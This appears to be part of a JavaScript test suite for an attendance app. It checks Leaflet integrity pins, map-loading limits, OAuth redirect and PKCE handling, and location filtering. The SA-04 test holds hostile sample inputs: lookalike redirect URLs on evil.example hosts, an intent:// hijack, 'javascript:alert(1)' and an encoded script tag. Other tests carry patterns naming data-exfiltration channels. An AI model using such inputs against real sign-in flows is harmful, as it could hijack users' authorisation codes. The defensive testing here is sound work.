  assert.doesNotMatch(policies['index.html meta'][0], /openstreetmap\.org(?!\s|;|$)|\*\.tile|a\.tile|\{s\}/, 'one exact host, no subdomain wildcard');
});

// The two files that run or style the page are pinned to the SRI hashes Leaflet itself publishes for 1.9.4 on its download
// page (the unpkg snippet), so the pin does not rest on our own copy. The published CSS has CRLF line ends, the JS has LF; each
// is hashed in that form, whatever line ends a checkout gives (.gitattributes stores LF). The PNGs and LICENSE are inert under
// the CSP and pinned by tests/vendor-leaflet.test.js. Checked at review on 2026-12-28 (REVIEW.md, Spec O).
const LEAFLET_PINS = {
  'leaflet.js': ['\n', 'sha256-20nQCchB9co0qIjJZRGuk2/Z9VM+kNiyxNV1lvTlZBo='],
  'leaflet.css': ['\r\n', 'sha256-p4NxAoJBhIIN+hmNHrzRCf9tD/miZyoHS5obTRR9BMY='],
};
test('OM-02 Leaflet comes only from vendor/leaflet-1.9.4, file for file as pinned, and never from a CDN or the first page load', async (t) => {
  for (const f of ['index.html', '_headers', ...JS.map((j) => j.name)].filter((f) => existsSync(join(ROOT, f)))) {
    assert.doesNotMatch(read(f), /(?:unpkg\.com|cdnjs\.cloudflare\.com|jsdelivr\.net[^\s'"]*leaflet|leafletjs\.com)/i, `${f}: no Leaflet from a CDN`);
  }
  assert.doesNotMatch(html, /<script[^>]+leaflet|<link[^>]+leaflet/i, 'Leaflet is loaded only when Zones or History opens, never by index.html');
  if (!existsSync(join(ROOT, LEAFLET_DIR))) return t.todo(`pending Spec O: ${LEAFLET_DIR} is not in the repo yet`);
  const { createHash } = await import('node:crypto');
  const walk = (d) => readdirSync(join(ROOT, d), { withFileTypes: true }).flatMap((e) => (e.isDirectory() ? walk(`${d}/${e.name}`) : [`${d}/${e.name}`]));
  const files = walk(LEAFLET_DIR).map((f) => f.slice(LEAFLET_DIR.length + 1)).sort();
  assert.deepEqual(files.filter((f) => !/^images\/[\w-]+\.png$/.test(f)), ['LICENSE', 'leaflet.css', 'leaflet.js'], 'only the library, its CSS, its icons and its licence');
  assert.match(readFileSync(join(ROOT, LEAFLET_DIR, 'leaflet.js'), 'utf8').slice(0, 300), /Leaflet 1\.9\.4/);
  for (const [f, [eol, pin]] of Object.entries(LEAFLET_PINS)) {
    const text = readFileSync(join(ROOT, LEAFLET_DIR, f), 'latin1').replace(/\r?\n/g, eol);
    assert.equal(`sha256-${createHash('sha256').update(Buffer.from(text, 'latin1')).digest('base64')}`, pin, `${f} is Leaflet 1.9.4 as published`);
  }
});

test('OM-03 no name reaches Leaflet as HTML; tiles come only from the OSM host with the origin as referrer', (t) => {
  const files = mapJs();
  if (!files.length) return t.todo('pending Spec O: no file uses Leaflet yet');
  // The first argument of every Leaflet call that takes HTML (or the html / attribution option) must be a DOM node or a fixed string.
  const sinks = /\.(?:bindTooltip|bindPopup|setContent|setTooltipContent|setPopupContent)\s*\(\s*([^,)]*)|\b(?:html|attribution)\s*:\s*([^,}\n]*)/g;
  for (const { name, text } of files) {
    const src = stripComments(text);
    for (const m of src.matchAll(sinks)) {
      const arg = (m[1] ?? m[2]).trim();
      const node = /^(?:el|document\.createElement|document\.createTextNode)\s*\(/.test(arg)
        || (/^\w+$/.test(arg) && new RegExp(`\\b(?:const|let)\\s+${arg}\\s*=\\s*(?:el|document\\.createElement)\\s*\\(`).test(src));
      const fixed = /^(['"])[^'"]*\1$/.test(arg) || /^`[^`$]*`$/.test(arg);
      assert.ok(node || fixed, `${name}: ${m[0].trim()} gives Leaflet a built string (use a DOM node made with el())`);
    }
    for (const m of src.matchAll(/L\.tileLayer\s*\(\s*([^,)]+)/g)) {
      assert.equal(m[1].trim().replace(/^['"`]|['"`]$/g, ''), `${TILE}/{z}/{x}/{y}.png`, `${name}: the one tile address`);
    }
    if (/L\.tileLayer/.test(src)) assert.match(src, /referrerPolicy\s*:\s*['"]strict-origin-when-cross-origin['"]/, `${name}: OSM asks for the origin`);
    assert.doesNotMatch(src, /google[^'"`]*\{[zxy]\}|mt\d?\.google|khms/i, `${name}: no Google tiles in Leaflet`);
  }
});

// ---------- Spec Q3: "Show my zones" on the check-in screen (THREAT_MODEL 5.31, T-171 and T-172) ----------
// No request reaches OpenStreetMap before the button is pressed: the map code (which alone loads Leaflet, which alone asks for
// tiles) is reached from the check-in screen only by a dynamic import inside the button's handler. The position stays on the device.
const bodyOf = (src, head) => {
  const i = src.indexOf(head);
  if (i < 0) return null;
  let depth = 0;
  for (let j = src.indexOf('{', i); j < src.length; j++) {
    if (src[j] === '{') depth++;
    else if (src[j] === '}' && --depth === 0) return src.slice(i, j + 1);
  }
  return null;
};
test('QC-01 the check-in screen asks nothing of OpenStreetMap until "Show my zones" is pressed, and never sends the position', (t) => {
  if (!existsSync(join(ROOT, 'js/my-zones.js'))) return t.todo('pending Spec Q3: js/my-zones.js is not in the repo yet');
  const src = stripComments(read('js/my-zones.js'));
  const checkin = stripComments(read('js/checkin.js'));
  const MAP_CODE = /['"]\.\/(?:map|map-loader)\.js['"]|leaflet|openstreetmap|\bL\./i;
  assert.doesNotMatch(checkin, MAP_CODE, 'checkin.js names no map code');
  assert.doesNotMatch(html.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, ''), /openstreetmap|leaflet/i, 'index.html neither loads nor preconnects to the map or its tiles (the CSP only allows them)');
  // Leaflet is loaded only by map.js's own functions (the Zones, History and my-zones maps all go through them).
  for (const { name, text } of JS.filter(({ name }) => !['js/map.js', 'js/map-loader.js'].includes(name))) {
    assert.doesNotMatch(stripComments(text), /\bloadLeaflet\b|tile\.openstreetmap\.org/, `${name}: Leaflet and tiles belong to map.js`);
  }
  // In my-zones.js the map code is imported only dynamically, only inside open(), and open() runs only on #zm-open's click.
  assert.doesNotMatch(src.replace(/await import\(\s*['"]\.\/map\.js['"]\s*\)/g, ''), MAP_CODE, 'my-zones.js reaches the map code one way only');
  const open = bodyOf(src, 'async function open(');
  assert.ok(open && /await import\(\s*['"]\.\/map\.js['"]\s*\)/.test(open), 'the dynamic import is inside open()');
  assert.deepEqual(src.match(/(?<![-.#\w])open\b(?!\s*\()/g)?.length ?? 0, 1, 'open is handed to one place');
  assert.equal(src.replace(/\bfunction open\(/, '').match(/(?<![-.#\w])open\s*\(/g), null, 'open() is never called directly');
  assert.match(src, /\$\(\s*['"]#zm-open['"]\s*\)\??\.addEventListener\(\s*['"]click['"]\s*,\s*open\s*\)/, 'and that place is the button\'s click');
  // The position: read here, drawn here. my_zones takes nothing; nothing else leaves the page or is stored.
  assert.deepEqual(src.match(/\brpc\([^)]*\)/g), ["rpc('my_zones')"], 'one call, with no arguments');
  assert.doesNotMatch(src, /\bfetch\(|sendBeacon|XMLHttpRequest|WebSocket|EventSource|postMessage|localStorage|sessionStorage|indexedDB|document\.cookie/, 'the position goes nowhere and is kept nowhere');
});

// ---------- SA: Spec S, the website's app side (THREAT_MODEL T-183, T-185, T-186, T-188; REVIEW S-23) ----------
// The native shell is faked: globalThis.Capacitor with the three plugins the page may use.
const appMode = () => import(pathToFileURL(join(ROOT, 'js/app-mode.js')).href);
const fakeShell = () => {
  const calls = [];
  const plugins = {
    BackgroundGeolocation: { addWatcher: async (o, cb) => (calls.push(['addWatcher']), (fakeShell.push = cb), 'w1'), removeWatcher: async () => calls.push(['removeWatcher']) },
    Browser: { open: async (a) => calls.push(['open', a.url]), close: async () => calls.push(['close']) },
    App: { addListener: () => ({}) },
  };
  globalThis.Capacitor = { isNativePlatform: () => true, registerPlugin: (n) => plugins[n] ?? (calls.push(['unknown plugin', n]), {}) };
  return calls;
};

test('SA-04 the return address: only the exact app address with a Supabase-shaped code is used, and only a matching PKCE verifier can finish it (T-185)', async () => {
  const { APP_RETURN, returnCode, signInApp, finishSignIn } = await appMode();
  assert.equal(APP_RETURN, 'com.ippe.attendance://login-callback');
  const code = '0b7c4c8e-3f1a-4d2b-9a6e-5c1f2e3d4a5b';
  assert.equal(returnCode(`${APP_RETURN}?code=${code}`), code);
  for (const url of [`${APP_RETURN}x?code=${code}`, `${APP_RETURN}/?code=${code}`, `${APP_RETURN}.evil.example?code=${code}`,
    `COM.IPPE.ATTENDANCE://login-callback?code=${code}`, `com.ippe.attendance.evil://login-callback?code=${code}`, `https://ippe-attendance.pages.dev/?code=${code}`,
    `intent://login-callback?code=${code}#Intent;scheme=com.ippe.attendance;end`, `${APP_RETURN}?code=`, `${APP_RETURN}?code=abc`, `${APP_RETURN}?code=${'a'.repeat(129)}`,
    `${APP_RETURN}?code=%3Cscript%3E1234567890`, `${APP_RETURN}?code=${code}%00`, `${APP_RETURN}?error=access_denied`, `${APP_RETURN}`, null, 42, { toString: () => `${APP_RETURN}?code=${code}` }]) {
    assert.equal(returnCode(url), null, String(url));
  }
  const calls = fakeShell();
  try {
    let asked = null;
    const sb = (url) => ({ auth: { signInWithOAuth: async (a) => ((asked = a), { data: { url }, error: null }), exchangeCodeForSession: async (c) => (calls.push(['exchange', c]), { error: null }) } });
    for (const bad of ['javascript:alert(1)', 'http://accounts.google.com/x', 'intent://x', '', undefined]) {
      await assert.rejects(signInApp(sb(bad)), /bad_sign_in_address/, String(bad));
    }
    assert.deepEqual(calls, [], 'a non-https sign-in address is never opened');
    await signInApp(sb('https://example.supabase.co/auth/v1/authorize?x=1'));
    assert.equal(asked.options.redirectTo, APP_RETURN);
    assert.equal(asked.options.skipBrowserRedirect, true, 'the web view never navigates to Google itself');
    assert.deepEqual(calls, [['open', 'https://example.supabase.co/auth/v1/authorize?x=1']]);
    calls.length = 0;
    assert.equal(await finishSignIn(sb(''), `${APP_RETURN}.evil?code=${code}`), false);
    assert.deepEqual(calls, [], 'a wrong address is never exchanged');
    assert.equal(await finishSignIn(sb(''), `${APP_RETURN}?code=${code}`), true);
    assert.deepEqual(calls.filter(([k]) => k === 'exchange'), [['exchange', code]]);
  } finally {
    delete globalThis.Capacitor;
  }
  // PKCE in both storages: a code without this browser's verifier is useless, so a scheme hijacker or a planted code gets nothing.
  const api = stripComments(read('js/api.js'));
  assert.equal(api.match(/flowType: 'pkce'/g)?.length, 2);
  assert.doesNotMatch(api, /implicit/);
});

test('SA-05 the session: localStorage only when Capacitor says native, sessionStorage otherwise; no idle sign-out only in the app (T-186)', async () => {
  const api = stripComments(read('js/api.js'));
  assert.match(api, /inApp\(\)\s*\?\s*createClient\(SUPABASE_URL, SUPABASE_ANON_KEY, \{ auth: \{ flowType: 'pkce', storage: window\.localStorage \} \}\)\s*:\s*createClient\(SUPABASE_URL, SUPABASE_ANON_KEY, \{ auth: \{ flowType: 'pkce', storage: window\.sessionStorage \} \}\)/);
  for (const { name, text } of JS) if (name !== 'js/api.js') assert.doesNotMatch(stripComments(text), /localStorage/, `${name} uses localStorage`);
  const { inApp } = await appMode();
  try {
    for (const [shell, want] of [[undefined, false], [{}, false], [{ isNativePlatform: () => 'true' }, false], [{ isNativePlatform: () => 1 }, false],
      [{ isNativePlatform: () => { throw new Error('x'); } }, false], [{ isNativePlatform: true }, false], [{ isNativePlatform: () => true }, true]]) {
      if (shell === undefined) delete globalThis.Capacitor; else globalThis.Capacitor = shell;
      assert.equal(inApp(), want, JSON.stringify(shell));
    }
  } finally {
    delete globalThis.Capacitor;
  }
  const app = stripComments(read('js/app.js'));
  assert.deepEqual(app.match(/[^\n]*session\.start\([^\n]*/g)?.map((l) => l.trim().startsWith('if (!inApp()) session.start(')), [true], 'the idle and 8-hour sign-out is skipped only in the app');
  assert.match(app, /\$\('#btn-logout'\)\.addEventListener\('click', stopTracking\)/, 'signing out stops the location service');
  assert.match(app, /sb\.auth\.signOut\(\{ scope: 'local' \}\)/);
});

test('SA-12 Turnstile is passed before either sign-in starts, in the browser and in the app', () => {
  const app = stripComments(read('js/app.js'));
  const h = bodyOf(app, "on($('#btn-login'),");
  assert.ok(h, 'the sign-in handler');
  const gate = h.indexOf('await gate.verify()');
  assert.ok(gate >= 0 && gate < h.indexOf('signInApp(sb)') && gate < h.indexOf('signInWithOAuth('));
  assert.equal(stripComments(read('js/app-mode.js')).match(/signInWithOAuth\(/g)?.length, 1, 'signInApp is the only other sign-in, and the handler calls it after the gate');
  for (const { name, text } of JS) if (name !== 'js/app.js') assert.doesNotMatch(stripComments(text), /(?<!function )\bsignInApp\(/, `${name} starts a sign-in`);
});

test('SA-13 p_app is sent only from the app, and only by check_in (the server still decides, T-182)', () => {
  const uses = JS.flatMap(({ name, text }) => [...stripComments(text).matchAll(/[^\n]*\bp_app\b[^\n]*/g)].map((m) => `${name}: ${m[0].trim()}`));
  assert.equal(uses.length, 1, uses.join('\n'));
  assert.match(uses[0], /^js\/checkin\.js: return await rpc\('check_in', \{[^}]*\.\.\.\(inApp\(\) && \{ p_app: true \}\) \}\)/);
});

test("SA-14 in the app HR keeps only their own screens; the page's hiding is not the control (roles are enforced by the server)", async () => {
  const { appSections } = await appMode();
  const all = ['dashboard', 'my', 'checkin', 'requests', 'people', 'zones', 'reports', 'audit', 'history', 'holidays', 'policies', 'balances', 'app'];
  assert.deepEqual(appSections('hr', all, true), ['dashboard', 'my', 'history', 'holidays', 'policies', 'app']);
  assert.deepEqual(appSections('hr', all, false), all, 'the website keeps the HR panel');
  for (const role of ['employee', 'supervisor']) assert.deepEqual(appSections(role, all, true), all, 'other roles are not changed');
});

test('SA-02 the location service drops fake, broken and too-frequent readings before ping_location (T-183)', async () => {
  const { startTracking, stopTracking, PING_MS } = await appMode();
  const calls = fakeShell();
  const real = Date.now;
  let now = Date.parse('2026-12-16T05:00:00Z');
  Date.now = () => now;
  const sent = [];
  try {
    await startTracking((r) => sent.push(r));
    const ok = { latitude: 12.97, longitude: 77.59, accuracy: 20, simulated: false };
    for (const bad of [{ simulated: true }, { latitude: NaN }, { longitude: Infinity }, { latitude: 91 }, { longitude: -181 }, { accuracy: -Infinity },
      { latitude: '12.97' }, { accuracy: undefined }]) fakeShell.push({ ...ok, ...bad });
    fakeShell.push(null);
    assert.deepEqual(sent, [], 'no fake or broken reading is passed on');
    fakeShell.push(ok);
    now += PING_MS - 1;
    fakeShell.push(ok);
    assert.equal(sent.length, 1, 'at most one reading per 2 minutes');
    now += 1;
    fakeShell.push(ok);
    assert.deepEqual(sent, [{ lat: 12.97, lng: 77.59, accuracy: 20 }, { lat: 12.97, lng: 77.59, accuracy: 20 }]);
    await stopTracking();
    now += PING_MS;
    fakeShell.push(ok);
    assert.equal(sent.length, 2, 'nothing is sent after the service is stopped');
    assert.deepEqual(calls.filter(([k]) => k === 'unknown plugin'), []);
  } finally {
    Date.now = real;
    delete globalThis.Capacitor;
  }
});

test('SA-15 the app side adds no network path and no plugin beyond the three it needs; the download link is our own release page', () => {
  for (const f of ['js/app-mode.js', 'js/app-page.js']) {
    const src = stripComments(read(f));
    assert.doesNotMatch(src, /\bfetch\(|sendBeacon|XMLHttpRequest|WebSocket|EventSource|postMessage|indexedDB|document\.cookie|\bimport\(/, f);
    assert.deepEqual([...new Set([...src.matchAll(/plugin\('(\w+)'\)/g)].map((m) => m[1]))].sort(), f === 'js/app-mode.js' ? ['App', 'BackgroundGeolocation', 'Browser'] : [], f);
  }
  const links = [...html.matchAll(/<a\b[^>]*\shref="(https?:[^"]+)"/g)].map((m) => m[1]);  // <link> preconnects are the CSP's business (F-07)
  assert.ok(links.includes('https://github.com/iamh2s/IPPE-ATTENTANCE-MANAGEMENT/releases/latest'));
  for (const l of links) assert.match(l, /^https:\/\/(github\.com\/iamh2s\/IPPE-ATTENTANCE-MANAGEMENT\/releases\/latest|www\.openstreetmap\.org\/copyright)$/, l);
});
